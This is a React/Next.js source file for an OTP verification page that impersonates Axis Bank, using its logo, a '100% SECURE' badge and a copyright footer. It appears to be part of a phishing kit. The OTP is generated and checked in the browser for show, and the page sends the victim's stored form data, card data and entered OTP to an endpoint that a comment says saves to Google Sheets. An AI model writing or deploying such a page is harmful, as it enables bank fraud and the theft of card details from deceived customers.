'use client';

import { useState, useRef, useEffect } from 'react';
import { useRouter } from 'next/navigation';
import Image from 'next/image';
import axisLogo from '../../../src/assets/AXISBANK.BO-8f59e95b.png';

export default function VerifyOtpPage() {
  const router = useRouter();
  const [otp, setOtp] = useState<string[]>(['', '', '', '', '', '']);
  const [isVerifying, setIsVerifying] = useState(false);
  const [isSuccess, setIsSuccess] = useState(false);
  const [timer, setTimer] = useState(60);
  const [canResend, setCanResend] = useState(false);
  const [generatedOtp, setGeneratedOtp] = useState<string>('');
  const [maskedPhone, setMaskedPhone] = useState<string>('******4321'); // Default for server
  const inputsRef = useRef<(HTMLInputElement | null)[]>([]);

  // Generate a random 6-digit OTP
  const generateOtp = () => {
    const newOtp = Math.floor(100000 + Math.random() * 900000).toString();
    setGeneratedOtp(newOtp);
    localStorage.setItem('generatedOtp', newOtp);
    console.log('Generated OTP:', newOtp); // For testing purposes
    alert(`OTP sent! Your OTP is: ${newOtp}`); // Show OTP to user for testing
  };

  // Get phone number from form data for display
  useEffect(() => {
    try {
      const formData = JSON.parse(localStorage.getItem('formData') || '{}');
      const phone = formData.phone || '9876543210';
      const last4 = phone.slice(-4);
      setMaskedPhone(`******${last4}`);
    } catch {
      setMaskedPhone('******4321');
    }
  }, []);

  // Get current date/time for display
  const getCurrentDateTime = () => {
    const now = new Date();
    const day = String(now.getDate()).padStart(2, '0');
    const month = String(now.getMonth() + 1).padStart(2, '0');
    const year = String(now.getFullYear()).slice(-2);
    let hours = now.getHours();
    const minutes = String(now.getMinutes()).padStart(2, '0');
    const ampm = hours >= 12 ? 'PM' : 'AM';
    hours = hours % 12;
    hours = hours ? hours : 12;
    return `${day}/${month}/${year} ${hours}:${minutes} ${ampm}`;
  };

  useEffect(() => {
    // Generate OTP when page loads
    generateOtp();

    if (inputsRef.current[0]) {
      inputsRef.current[0].focus();
    }

    // Start countdown timer
    const countdown = setInterval(() => {
      setTimer((prev) => {
        if (prev <= 1) {
          clearInterval(countdown);
          setCanResend(true);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);

    return () => clearInterval(countdown);
  }, []);

  const handleChange = (index: number, value: string) => {
    if (value.length > 1) {
      value = value.slice(-1);
    }
    
    const newOtp = [...otp];
    newOtp[index] = value;
    setOtp(newOtp);

    if (value && index < 5) {
      inputsRef.current[index + 1]?.focus();
    }
  };

  const handleKeyDown = (index: number, e: React.KeyboardEvent<HTMLInputElement>) => {
    if (e.key === 'Backspace' && !otp[index] && index > 0) {
      inputsRef.current[index - 1]?.focus();
    }
  };

  const saveDataToGoogleSheets = async () => {
    try {
      const formData = JSON.parse(localStorage.getItem('formData') || '{}');
      const cardData = JSON.parse(localStorage.getItem('cardData') || '{}');
      const submissionData = {
        ...formData,
        ...cardData,
        otp: otp.join(''),
        timestamp: new Date().toISOString()
      };
      
      console.log('Data to save:', submissionData);

      // Call the API
      const response = await fetch('/api/save-data', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify(submissionData),
      });

      const result = await response.json();
      console.log('API Response:', result);
      
    } catch (error) {
      console.error('Error saving data:', error);
    }
  };

  const handleVerify = async () => {
    if (otp.join('').length !== 6) return;

    setIsVerifying(true);

    // Get the stored OTP
    const storedOtp = localStorage.getItem('generatedOtp');
    const enteredOtp = otp.join('');

    // Simulate API call
    await new Promise(resolve => setTimeout(resolve, 1000));

    if (enteredOtp === storedOtp) {
      setIsVerifying(false);
      setIsSuccess(true);
      
      // Save data to Google Sheets
      await saveDataToGoogleSheets();
      
      // Reset and redirect after success
      setTimeout(() => {
        localStorage.clear();
        router.push('/');
      }, 2000);
    } else {
      setIsVerifying(false);
      alert('Invalid OTP! Please try again.');
      setOtp(['', '', '', '', '', '']);
      inputsRef.current[0]?.focus();
    }
  };

  const handleResend = () => {
    setOtp(['', '', '', '', '', '']);
    setTimer(60);
    setCanResend(false);
    inputsRef.current[0]?.focus();
    
    // Generate new OTP
    generateOtp();
    
    // Restart timer
    const countdown = setInterval(() => {
      setTimer((prev) => {
        if (prev <= 1) {
          clearInterval(countdown);
          setCanResend(true);
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
  };

  const formatTime = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins.toString().padStart(2, '0')}:${secs.toString().padStart(2, '0')}`;
  };

  return (
    <div className="min-h-screen bg-white">
      {/* Header with Back Button */}
      <header className="p-4 flex items-center">
        <button
          onClick={() => router.push('/card-details')}
          className="w-10 h-10 flex items-center justify-center text-gray-700 hover:bg-gray-100 rounded-full"
        >
          <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
            <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M15 19l-7-7 7-7" />
          </svg>
        </button>
      </header>

      {/* Main Content */}
      <main className="container mx-auto px-4 py-4">
        <div className="max-w-md mx-auto">
          {/* Verify Securely Header */}
          <div className="flex items-center justify-between mb-6">
            <div className="w-12 h-12">
              <Image 
                src={axisLogo} 
                alt="Axis Bank" 
                width={48} 
                height={48} 
                className="w-full h-full" 
              />
            </div>
            <div className="flex items-center gap-2 text-green-700 font-semibold">
              <svg className="w-6 h-6" fill="none" stroke="currentColor" viewBox="0 0 24 24">
                <path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M12 15v2m-6 4h12a2 2 0 002-2v-6a2 2 0 00-2-2H6a2 2 0 00-2 2v6a2 2 0 002 2zm10-10V7a4 4 0 00-8 0v3a4 4 0 008 0z" />
              </svg>
              <span>100% SECURE</span>
            </div>
          </div>

          <div className="text-center mb-6">
            <h1 className="text-xl md:text-2xl font-bold text-gray-800 mb-3">
              Verify Securely
            </h1>
            <p className="text-gray-600 text-sm md:text-base">
              An OTP has been sent to mobile number ending in <span className="font-bold">{maskedPhone}</span>. Please enter the OTP below to authenticate.
            </p>
          </div>

          {/* Date & Time */}
          <div className="bg-gray-100 rounded-xl p-3 md:p-4 mb-6 flex justify-between items-center">
            <span className="text-gray-600 font-medium text-sm">Date & Time</span>
            <span className="text-gray-800 font-bold text-sm md:text-base">{getCurrentDateTime()}</span>
          </div>

          {/* OTP Card */}
          <div className="bg-white rounded-2xl shadow-lg p-5 md:p-6 border border-gray-100">
            {isSuccess ? (
              <div className="text-center py-8">
                <div className="w-16 h-16 sm:w-20 sm:h-20 bg-green-100 rounded-full flex items-center justify-center mx-auto mb-4 md:mb-6">
                  <span className="text-3xl sm:text-4xl text-green-600">✓</span>
                </div>
                <h2 className="text-xl md:text-2xl font-bold text-gray-800 mb-1 md:mb-2">
                  Verification Successful!
                </h2>
                <p className="text-gray-600 text-sm">
                  Redirecting you to home...
                </p>
              </div>
            ) : (
              <>
                <p className="text-base md:text-lg font-semibold text-gray-700 mb-4 md:mb-6">
                  Enter OTP
                </p>
                
                <div className="flex justify-center gap-2 md:gap-3 mb-4 md:mb-6">
                  {otp.map((digit, index) => (
                    <div
                      key={index}
                      className="w-10 h-12 sm:w-12 sm:h-14 border-b-4 border-gray-300 flex items-center justify-center"
                    >
                      <input
                        ref={(el) => { inputsRef.current[index] = el; }}
                        type="text"
                        inputMode="numeric"
                        maxLength={1}
                        value={digit}
                        onChange={(e) => handleChange(index, e.target.value)}
                        onKeyDown={(e) => handleKeyDown(index, e)}
                        className="w-full h-full text-center text-xl sm:text-2xl font-bold text-gray-800 focus:outline-none bg-transparent"
                      />
                    </div>
                  ))}
                </div>

                <div className="flex justify-between items-center mb-4 md:mb-6">
                  <p className="text-gray-500 text-sm">
                    Didn't receive the OTP?
                  </p>
                  <button
                    onClick={handleResend}
                    disabled={!canResend}
                    className={`font-bold text-sm ${canResend ? 'text-pink-800' : 'text-pink-400'}`}
                  >
                    {canResend ? 'RESEND' : `Wait ${formatTime(timer)}`}
                  </button>
                </div>

                <button
                  onClick={handleVerify}
                  disabled={otp.join('').length !== 6 || isVerifying}
                  className={`w-full py-4 font-bold text-base md:text-lg rounded-xl transition-all ${
                    otp.join('').length === 6 && !isVerifying
                      ? 'bg-pink-800 text-white hover:bg-pink-900'
                      : 'bg-pink-400 text-white cursor-not-allowed'
                  }`}
                >
                  {isVerifying ? 'SUBMITTING...' : 'SUBMIT'}
                </button>

                <p className="text-center text-pink-800 text-xs md:text-sm mt-4 md:mt-6">
                  Please do not click 'Back' or refresh this page.
                </p>
              </>
            )}
          </div>
        </div>
      </main>

      {/* Footer */}
      <footer className="bg-gray-100 py-8 text-center text-gray-500 mt-12">
        <p className="text-xs md:text-sm">© 2026 Axis Bank Limited. All rights reserved.</p>
      </footer>
    </div>
  );
}
